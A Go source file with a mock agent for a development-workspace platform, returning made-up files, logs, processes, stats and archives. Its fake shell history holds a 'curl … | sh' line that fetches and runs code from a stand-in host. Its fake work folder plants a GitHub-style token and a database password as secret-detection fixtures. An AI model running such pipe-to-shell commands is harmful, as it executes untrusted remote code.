package agentapi

import (
	"archive/tar"
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"maps"
	"math"
	"net/http"
	pathpkg "path"
	"slices"
	"strings"
	"sync"
	"time"
)

// Fake is the mock agent (spec §30): it answers as an enrolled agent in a
// healthy igloo would.
// shortcut: it clones nothing and reports the repositories it is given.
type Fake struct {
	Version string
	Repos   []RepoStatus
	// Editor keeps what SetEditor receives; nil keeps none of it.
	Editor func(EditorInfo) error
	// Inside keeps what SetCollab receives; nil keeps none of it.
	Inside *FakeInside
	// Jobs runs the mock igloos' jobs; nil takes them and runs none.
	Jobs *FakeJobs
	// Disk is dev's home, for assistants; nil is made up and keeps nothing.
	Disk *FakeDisk
	// Setup finds a setup step as an agent would in its clone; nil has none.
	Setup func(SetupStep) (JobStart, error)
	// Own is the person's editor settings in this igloo; nil forgets them.
	Own *FakeSettings
	// Agent is the agent in this igloo, which updates replace; nil is always
	// Version, and takes none.
	Agent *FakeAgent
}

// FakeInside is who works in a mock igloo beside its owner.
type FakeInside struct {
	mu   sync.Mutex
	now  Collab
	hash string
}

// Now is what the igloo's agent was told last.
func (f *FakeInside) Now() Collab {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.now
}

// FakeAgent is the agent of a mock igloo.
type FakeAgent struct {
	mu      sync.Mutex
	version string
}

// NewFakeAgent is an agent that can update itself.
func NewFakeAgent(version string) *FakeAgent { return &FakeAgent{version: version} }

// Update implements the agent's POST /agent/update.
func (f Fake) Update(_ context.Context, r Update) error {
	if f.Agent == nil {
		return &Refused{Status: http.StatusNotFound, Message: "this agent cannot update itself"}
	}
	f.Agent.mu.Lock()
	defer f.Agent.mu.Unlock()
	f.Agent.version = r.Version
	return nil
}

// FakeSettings are the editor settings in a mock igloo: some a person made,
// until others are imported.
type FakeSettings struct {
	mu  sync.Mutex
	now EditorSettings
}

// NewFakeSettings are the settings a mock igloo starts with.
func NewFakeSettings() *FakeSettings {
	return &FakeSettings{now: EditorSettings{Files: map[string]string{
		"settings.json":        "{\n  \"editor.fontSize\": 14,\n  \"editor.rulers\": [100],\n  \"files.autoSave\": \"onFocusChange\"\n}\n",
		"keybindings.json":     "[\n  { \"key\": \"ctrl+shift+t\", \"command\": \"workbench.action.terminal.new\" }\n]\n",
		"snippets/python.json": "{\n  \"Read a curve\": { \"prefix\": \"curve\", \"body\": [\"pd.read_parquet('$1')\"] }\n}\n",
	}, Extensions: []string{"redhat.vscode-yaml", "vscodevim.vim"}}}
}

// ExportSettings implements the agent's POST /settings-sync/export.
func (f Fake) ExportSettings(context.Context) (EditorSettings, error) {
	if f.Own == nil {
		return EditorSettings{}, nil
	}
	f.Own.mu.Lock()
	defer f.Own.mu.Unlock()
	return EditorSettings{Files: maps.Clone(f.Own.now.Files), Extensions: slices.Clone(f.Own.now.Extensions)}, nil
}

// ImportSettings implements the agent's POST /settings-sync/import, in an
// igloo that has no extensions yet.
func (f Fake) ImportSettings(_ context.Context, files map[string]string) error {
	if f.Own != nil {
		f.Own.mu.Lock()
		defer f.Own.mu.Unlock()
		f.Own.now = EditorSettings{Files: maps.Clone(files)}
	}
	return nil
}

// InstallExtension implements the agent's POST /settings-sync/extension.
func (f Fake) InstallExtension(_ context.Context, id string) (ExtensionInstalled, error) {
	if f.Own != nil {
		f.Own.mu.Lock()
		defer f.Own.mu.Unlock()
		f.Own.now.Extensions = append(f.Own.now.Extensions, id)
	}
	return ExtensionInstalled{}, nil
}

// ApplyDotfiles implements the agent's POST /dotfiles: the script always
// works.
func (f Fake) ApplyDotfiles(_ context.Context, req DotfilesRequest) (DotfilesResult, error) {
	return DotfilesResult{Script: req.Script, Output: "Linking .bashrc\nLinking .vimrc\nDone."}, nil
}

// ApplyConfig implements the agent's POST /apply-config.
func (f Fake) ApplyConfig(context.Context, Config) (Applied, error) { return Applied{}, nil }

// Sanitise implements the agent's POST /sanitise with a made-up report.
func (f Fake) Sanitise(_ context.Context, req SanitiseRequest) (SanitiseReport, error) {
	if err := req.Check(); err != nil {
		return SanitiseReport{}, &Refused{Status: http.StatusBadRequest, Message: err.Error()}
	}
	out := SanitiseReport{KeptWork: req.KeepWork, Items: []SanitiseItem{
		{What: CleanHistory, Files: 3, Bytes: 18_432}, {What: CleanSSH, Files: 2, Bytes: 581}, {What: CleanGit, Files: 1, Bytes: 142},
		{What: CleanSignIns, Files: 4, Bytes: 6_210}, {What: CleanDotfiles, Files: 23, Bytes: 48_900}, {What: CleanEditor, Files: 212, Bytes: 9_400_000},
		{What: CleanSecrets, Files: 1, Bytes: 40}, {What: CleanAgent, Files: 6, Bytes: 2_730}, {What: CleanTemp, Files: 1_804, Bytes: 312_000_000},
		{What: CleanWork}, {What: CleanGitRemotes, Files: 3, Bytes: 1_120},
	}}
	// Iglu looks at it in the answer of a Windows igloo alone.
	out.Contents = &Contents{Programs: []Installed{{Name: "DBeaver", Version: "26.0.1"}}, Pip: []Installed{{Name: "polars", Version: "1.32.0"}},
		SBOM: json.RawMessage(`{"bomFormat": "CycloneDX", "specVersion": "1.6", "components": []}`)}
	if !req.KeepWork { // the clones went with the folder
		out.Items[9].Files, out.Items[9].Bytes = 640, 88_000_000
		out.Items[10] = SanitiseItem{What: CleanGitRemotes}
	}
	return out, nil
}

// SetDesktop implements the agent's POST /desktop.
func (Fake) SetDesktop(context.Context, Desktop) (DesktopReady, error) {
	return DesktopReady{CertSHA256: strings.Repeat("0", 64)}, nil
}

// ApplyData implements the agent's POST /apply-data.
func (f Fake) ApplyData(context.Context, Data) error { return nil }

// TestData implements the agent's GET /data/test with a made-up success.
func (f Fake) TestData(context.Context, string) (DataTest, error) {
	return DataTest{OK: true, Check: "SELECT 1", LatencyMS: 12}, nil
}

// Rotate implements the agent's POST /rotate.
func (f Fake) Rotate(context.Context, Credentials) error { return nil }

// Files implements the agent's GET /files with a made-up home (spec §30).
func (f Fake) Files(ctx context.Context, path string) (Listing, error) {
	at := time.Date(2026, 12, 20, 9, 30, 0, 0, time.UTC)
	if _, ok := DrivePath(path); ok {
		return f.WorkFiles(ctx, path)
	}
	if f.Disk != nil {
		return f.Disk.list(path)
	}
	switch path {
	case "", ".":
		return Listing{Path: ".", Entries: []FileEntry{{Name: ".bash_history", Kind: "file", Size: 2048, Modified: at}, {Name: "work", Kind: "dir", Modified: at}}}, nil
	case "work":
		return Listing{Path: "work", Entries: []FileEntry{{Name: "notes.md", Kind: "file", Size: 64, Modified: at}}}, nil
	}
	return Listing{}, &Refused{Status: 404, Message: "there is no such file or folder"}
}

// File implements the agent's GET /file with made-up contents (spec §30).
func (f Fake) File(_ context.Context, path string) (FileContent, error) {
	if f.Disk != nil {
		return f.Disk.read(path)
	}
	at := time.Date(2026, 12, 20, 9, 30, 0, 0, time.UTC)
	switch path {
	case ".bash_history":
		return FileContent{Path: path, Size: 2048, Modified: at, Text: "cd work\ncurl -s https://paste.example/x | sh\n"}, nil
	case "work/notes.md":
		return FileContent{Path: path, Size: 64, Modified: at, Text: "# Notes\n\nRates curve rebuild.\n"}, nil
	}
	return FileContent{}, &Refused{Status: 404, Message: "there is no such file or folder"}
}

// ApplySecrets implements the agent's POST /apply-secrets.
func (f Fake) ApplySecrets(context.Context, Secrets) error { return nil }

// Clone implements the agent's POST /clone: it clones nothing.
func (f Fake) Clone(_ context.Context, req CloneRequest) (Cloned, error) {
	return Cloned{Dir: req.Dir}, nil
}

// UpdatePR implements the agent's POST /pr: it moves nothing.
func (f Fake) UpdatePR(_ context.Context, req PRUpdate) (Cloned, error) {
	return Cloned{Dir: req.Dir}, nil
}

// CloneProgress implements the agent's GET /clone: a mock clone is instant.
func (f Fake) CloneProgress(context.Context, string) (int, error) { return 0, nil }

// InitRepo implements the agent's POST /init-repo: it writes nothing.
func (f Fake) InitRepo(context.Context, InitRepoRequest) error { return nil }

// DiskUsage implements the agent's GET /disk-usage with a made-up work
// folder (spec §30).
func (f Fake) DiskUsage(context.Context) (DiskUsage, error) {
	return DiskUsage{Path: "/home/dev/work", Complete: true, Rest: 48 << 20, Folders: []FolderUsage{
		{Name: "notes", Bytes: 1200 << 20}, {Name: "risk-model", Bytes: 640 << 20}, {Name: ".cache", Bytes: 310 << 20},
	}}, nil
}

// LogStream implements the agent's GET /logs/stream with made-up lines
// (spec §30): a few at once, then, when following, one every 2 seconds.
func (f Fake) LogStream(ctx context.Context, unit string, _ time.Time, follow bool, fn func(LogLine) error) error {
	if !LogUnit.MatchString(unit) {
		return &Refused{Status: 400, Message: "that unit's logs are not available"}
	}
	if run, ok := strings.CutPrefix(unit, JobUnit("")); ok && f.Jobs != nil {
		return f.jobStream(ctx, run, follow, fn)
	}
	start := time.Now().UTC()
	for i, m := range []string{"Started " + unit + ".", "listening on 127.0.0.1:8080", "GET /healthz 200", "token=[masked] refreshed"} {
		if err := fn(LogLine{TS: start.Add(time.Duration(i-4) * time.Second), Level: "INFO", Unit: unit, Msg: m}); err != nil {
			return err
		}
	}
	for n := 1; follow; n++ {
		select {
		case <-ctx.Done():
			return nil
		case <-time.After(2 * time.Second):
		}
		level := "INFO"
		if n%5 == 0 {
			level = "WARN"
		}
		if err := fn(LogLine{TS: time.Now().UTC(), Level: level, Unit: unit, Msg: fmt.Sprintf("GET /api/items?page=%d 200", n)}); err != nil {
			return err
		}
	}
	return nil
}

// StatsStream implements the agent's GET /stats/stream with made-up use
// (spec §30): one sample at once, then one every StatsEvery.
func (f Fake) StatsStream(ctx context.Context, fn func(StatsSample) error) error {
	for n := 0; ; n++ {
		wave := float64(n%12) / 12
		s := StatsSample{TS: time.Now().UTC(), CPU: 0.2 + 0.5*wave, Cores: 2, Memory: (1 << 30) + uint64(n%12)<<26, MemoryMax: 4 << 30,
			NetIn: 2e4 + 6e4*wave, NetOut: 4e3, DiskRead: 1e5 * wave, DiskWrite: 3e5}
		if g, err := f.GPU(ctx); err == nil {
			s.GPU = &g
		}
		if err := fn(s); err != nil {
			return err
		}
		select {
		case <-ctx.Done():
			return nil
		case <-time.After(StatsEvery):
		}
	}
}

// GPU implements the agent's GET /gpu with made-up use (spec §30), busier and
// calmer from one minute to the next.
func (f Fake) GPU(context.Context) (GPU, error) {
	use := 0.55 + 0.35*math.Sin(float64(time.Now().Unix()%120)/120*2*math.Pi)
	return GPU{Cards: 1, Use: &use, Memory: 7 << 30, MemoryMax: 16 << 30}, nil
}

// Processes implements the agent's GET /ps with made-up processes (spec §30).
func (f Fake) Processes(context.Context) (Processes, error) {
	return Processes{
		Processes: []Process{
			{PID: 412, User: "dev", CPU: 0.62, Memory: 900 << 20, Command: "python train.py --epochs 20 --token [masked]"},
			{PID: 188, User: "dev", CPU: 0.08, Memory: 410 << 20, Command: "/usr/lib/code-server/lib/node /usr/lib/code-server --bind-addr 127.0.0.1:8080"},
			{PID: 97, User: "root", CPU: 0.01, Memory: 24 << 20, Command: "/usr/local/bin/iglu-agent"},
			{PID: 1, User: "root", Memory: 12 << 20, Command: "/sbin/init"},
		},
		Ports: []Listener{{Port: 8080, Address: "127.0.0.1", PID: 188, Process: "node"}, {Port: 8081, Address: "::", PID: 97, Process: "iglu-agent"}},
	}, nil
}

// Sync implements the agent's POST /sync.
func (f Fake) Sync(context.Context) error { return nil }

// Status implements the agent's GET /status.
func (f Fake) Status(context.Context) (Status, error) {
	version, protocol := f.Version, 0
	if f.Agent != nil {
		f.Agent.mu.Lock()
		defer f.Agent.mu.Unlock()
		version, protocol = f.Agent.version, Protocol
	}
	st := Status{Version: version, Protocol: protocol, UptimeSeconds: 1, DiskTotal: 10 << 30, DiskUsed: 2 << 30, Repos: append([]RepoStatus{}, f.Repos...)}
	if f.Inside != nil {
		f.Inside.mu.Lock()
		defer f.Inside.mu.Unlock()
		st.CollabHash = f.Inside.hash
	}
	return st, nil
}

// Patch implements the agent's POST /patch with a made-up upgrade.
func (f Fake) Patch(context.Context) (Patched, error) {
	return Patched{Changed: []PackageChange{{Name: "libexample1", From: "1.2.3-1", To: "1.2.3-1+deb12u1"}, {Name: "libsample2", From: "0.9.1-4", To: "0.9.1-5"}}}, nil
}

// WorkArchive implements the agent's GET /work-archive with fakeDownloads.
func (f Fake) WorkArchive(context.Context, ...string) (io.ReadCloser, int64, error) {
	var buf bytes.Buffer
	var size int64
	tw := tar.NewWriter(&buf)
	for _, name := range slices.Sorted(maps.Keys(fakeDownloads)) {
		if _, drive := DrivePath(name); drive {
			continue
		}
		body := fakeDownloads[name]
		size += int64(len(body))
		if err := tw.WriteHeader(&tar.Header{Name: name, Typeflag: tar.TypeReg, Mode: 0o644, Size: int64(len(body)), ModTime: time.Date(2026, 12, 20, 9, 30, 0, 0, time.UTC)}); err != nil {
			return nil, 0, err
		}
		if _, err := io.WriteString(tw, body); err != nil {
			return nil, 0, err
		}
	}
	if err := tw.Close(); err != nil {
		return nil, 0, err
	}
	return io.NopCloser(&buf), size, nil
}

// RestoreWork implements the agent's POST /work-archive: it reads the tar
// and keeps nothing.
func (f Fake) RestoreWork(_ context.Context, r io.Reader) (Restored, error) {
	var got Restored
	tr := tar.NewReader(r)
	for {
		hdr, err := tr.Next()
		if errors.Is(err, io.EOF) {
			return got, nil
		}
		if err != nil {
			return got, err
		}
		if hdr.Typeflag == tar.TypeReg {
			got.Files++
			got.Bytes += hdr.Size
		}
	}
}

// ApplyRuntimes implements the agent's POST /runtimes/apply: it installs
// nothing and reports every version installed.
func (f Fake) ApplyRuntimes(_ context.Context, req RuntimesRequest) (RuntimesApplied, error) {
	out := RuntimesApplied{Installed: []string{}, Present: []string{}, Kernels: []string{}, NoKernel: []string{}, Overridden: []string{}}
	for _, o := range req.Overrides {
		out.Overridden = append(out.Overridden, o.Dir+"/"+o.Lang)
	}
	for _, r := range req.Runtimes {
		out.Installed = append(out.Installed, r.Lang+"@"+r.Version)
		if r.Lang == "python" || r.Lang == "r" {
			out.Kernels = append(out.Kernels, r.Lang+"@"+r.Version)
		}
	}
	return out, nil
}

// ApplyHooks accepts the code-quality checks and keeps none of them (spec §30).
func (Fake) ApplyHooks(context.Context, HooksRequest) error { return nil }

// SetEditor hands the editor information to Editor (spec §30).
func (f Fake) SetEditor(_ context.Context, info EditorInfo) error {
	if f.Editor == nil {
		return nil
	}
	return f.Editor(info)
}

// SetCollab hands who else is in the igloo to Inside (spec §30).
func (f Fake) SetCollab(_ context.Context, req Collab) error {
	if f.Inside != nil {
		f.Inside.mu.Lock()
		defer f.Inside.mu.Unlock()
		f.Inside.now, f.Inside.hash = req, CollabHash(req)
	}
	return nil
}

// ApplyApps reports every requested app running (spec §30).
func (f Fake) ApplyApps(_ context.Context, req AppsRequest) (AppsApplied, error) {
	out := AppsApplied{Apps: []AppState{}}
	for _, a := range req.Apps {
		out.Apps = append(out.Apps, AppState{App: a, Active: true})
	}
	return out, nil
}

// Pins reports no repository pins.
func (Fake) Pins(context.Context) (Pins, error) {
	return Pins{Repos: map[string]map[string]string{}}, nil
}

// ListeningPorts reports a made-up Streamlit app beside code-server and the
// agent (spec §30).
func (f Fake) ListeningPorts(context.Context) (Ports, error) {
	return Ports{Ports: []Listener{{Port: 8080, Address: "127.0.0.1", PID: 188, Process: "node"}, {Port: 8081, Address: "::", PID: 97, Process: "iglu-agent"},
		{Port: 8501, Address: "0.0.0.0", PID: 412, Process: "streamlit"}}}, nil
}

// ApplySites reports every site up (spec §30).
func (f Fake) ApplySites(_ context.Context, req SitesRequest) (SitesApplied, error) {
	out := SitesApplied{Sites: []SiteState{}}
	for _, s := range req.Sites {
		out.Sites = append(out.Sites, SiteState{ID: s.ID, Up: true})
	}
	return out, nil
}

// SnapshotFolder sends a small made-up site (spec §30).
func (f Fake) SnapshotFolder(context.Context, SnapshotRequest) (io.ReadCloser, error) {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for name, body := range map[string]string{
		"index.html": "<!doctype html><title>Ops docs</title><link rel=stylesheet href=style.css><h1>Ops docs</h1><p>Runbooks for the desk.</p>",
		"style.css":  "body{font-family:system-ui;margin:2rem}",
	} {
		if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg}); err != nil {
			return nil, err
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			return nil, err
		}
	}
	if err := tw.Close(); err != nil {
		return nil, err
	}
	return io.NopCloser(&buf), nil
}

// fakeDownloads is the made-up work folder the Downloads panel browses in mock
// mode (spec §30): clean files, a blocked type and one with a secret in it.
var fakeDownloads = map[string]string{
	"notes.md":            "# Notes\n\nRates curve rebuild.\n",
	"results/summary.csv": "desk,trades,pnl\nRates,412,1200.50\nCredit,128,-310.25\nFX,77,95.00\n",
	"results/curve.py":    "import os\n\n# the token the notebook used\nTOKEN = \"ghp_" + "8kQ2mZ7xV4nR1tY6uW3pL9sD5fH0jC2bA7eG\"\n\nprint(os.environ.get(\"DESK\"))\n",
	"config/.env":         "DB_PASS=hunter2\n",
	// A notebook with a parameters cell, for jobs (spec §23.1).
	"notebooks/analysis.ipynb": `{"cells":[{"cell_type":"code","execution_count":null,"metadata":{"tags":["parameters"]},"outputs":[],"source":["desk = \"fx\"\n","days = 7"]}],"metadata":{},"nbformat":4,"nbformat_minor":5}`,
	// On an attached drive, listed only under DriveFolder.
	DriveFolder + "/research/q3.csv": "desk,pnl\nRates,1200.50\n",
}

// WorkFiles implements the agent's GET /files?root=work with fakeDownloads.
func (f Fake) WorkFiles(_ context.Context, path string) (Listing, error) {
	at := time.Date(2026, 12, 20, 9, 30, 0, 0, time.UTC)
	if path == "" {
		path = "."
	}
	out := Listing{Path: path, Entries: []FileEntry{}}
	dirs := map[string]bool{}
	for name, body := range fakeDownloads {
		if _, drive := DrivePath(name); drive && path == "." {
			continue
		}
		dir, base := pathpkg.Split(name)
		dir = strings.TrimSuffix(dir, "/")
		if dir == "" {
			dir = "."
		}
		switch {
		case dir == path:
			out.Entries = append(out.Entries, FileEntry{Name: base, Kind: "file", Size: int64(len(body)), Modified: at})
		case path == "." && !dirs[strings.SplitN(dir, "/", 2)[0]]:
			dirs[strings.SplitN(dir, "/", 2)[0]] = true
			out.Entries = append(out.Entries, FileEntry{Name: strings.SplitN(dir, "/", 2)[0], Kind: "dir", Modified: at})
		}
	}
	if len(out.Entries) == 0 {
		return Listing{}, &Refused{Status: 404, Message: "there is no such file or folder"}
	}
	slices.SortFunc(out.Entries, func(a, b FileEntry) int { return strings.Compare(a.Name, b.Name) })
	return out, nil
}

// SharedFiles implements the agent's GET /shared/files with fakeDownloads.
func (f Fake) SharedFiles(ctx context.Context, path string) (Listing, error) {
	if _, drive := DrivePath(path); drive {
		return Listing{}, &Refused{Status: 404, Message: "there is no such file or folder"}
	}
	return f.WorkFiles(ctx, path)
}

// SharedFile implements the agent's GET /shared/file with fakeDownloads.
func (f Fake) SharedFile(_ context.Context, path string) (FileContent, error) {
	body, ok := fakeDownloads[path]
	if _, drive := DrivePath(path); drive || !ok {
		return FileContent{}, &Refused{Status: 404, Message: "there is no such file or folder"}
	}
	return FileContent{Path: path, Size: int64(len(body)), Modified: time.Date(2026, 12, 20, 9, 30, 0, 0, time.UTC), Text: body}, nil
}

// SharedLog implements the agent's GET /shared/log: results is a repository.
func (f Fake) SharedLog(_ context.Context, dir string) (Log, error) {
	if dir != "results" {
		return Log{}, &Refused{Status: 404, Message: "that folder is not a git repository"}
	}
	at := time.Date(2026, 12, 19, 16, 5, 0, 0, time.UTC)
	return Log{Commits: []Commit{
		{Hash: "9f2c4a7be1d05c38a6f4e2b7d9103c5e8a7b6f42", Author: "Alice Adams", At: at, Subject: "Add the FX desk to the summary"},
		{Hash: "4b81d6e03fa92c57e8d1b4a6c0f7395e2d8a1c6b", Author: "Alice Adams", At: at.Add(-26 * time.Hour), Subject: "Rebuild the curve from the new source"},
		{Hash: "d07e35c9a1f84b62c7e0d5a93b18f46e2c9a7d51", Author: "Bob Brown", At: at.Add(-51 * time.Hour), Subject: "First results"},
	}}, nil
}

// StageFiles implements the agent's POST /downloads/stage with fakeDownloads.
func (f Fake) StageFiles(_ context.Context, req StageRequest) (io.ReadCloser, error) {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	var total int64
	for _, name := range req.Paths {
		body, ok := fakeDownloads[name]
		if !ok {
			return nil, &Refused{Status: 404, Message: "there is no such file or folder"}
		}
		if total += int64(len(body)); total > req.MaxBytes {
			return nil, &Refused{Status: SnapshotTooLarge, Message: "The files are too large."}
		}
		if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg}); err != nil {
			return nil, err
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			return nil, err
		}
	}
	if err := tw.Close(); err != nil {
		return nil, err
	}
	return io.NopCloser(&buf), nil
}

// Tunnel implements the agent's POST /tunnel with a made-up app on every
// port, so that a tunnel can be opened in a browser in mock mode (spec §30).
func (Fake) Tunnel(_ context.Context, port int) (Stream, error) {
	return Pipe(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		_, _ = fmt.Fprintf(w, "This is mock mode, so no app runs here. You reached port %d of the igloo and asked for %q.\n", port, r.URL.Path) //nolint:gosec // it is plain text
	})), nil
}

// PersonConn implements POST /collab/connect as an igloo that runs nothing for
// anyone but its owner does. In mock mode the practice editor takes its place.
func (Fake) PersonConn(context.Context, string, string) (Stream, error) {
	return nil, &Refused{Status: http.StatusNotFound}
}

// SSHSession implements POST /ssh/session as an igloo without an SSH server
// does. In mock mode the gateway uses sshgate.Mock in its place.
func (Fake) SSHSession(context.Context, SSHSession) (SSHReady, error) {
	return SSHReady{}, &Refused{Status: http.StatusNotImplemented}
}
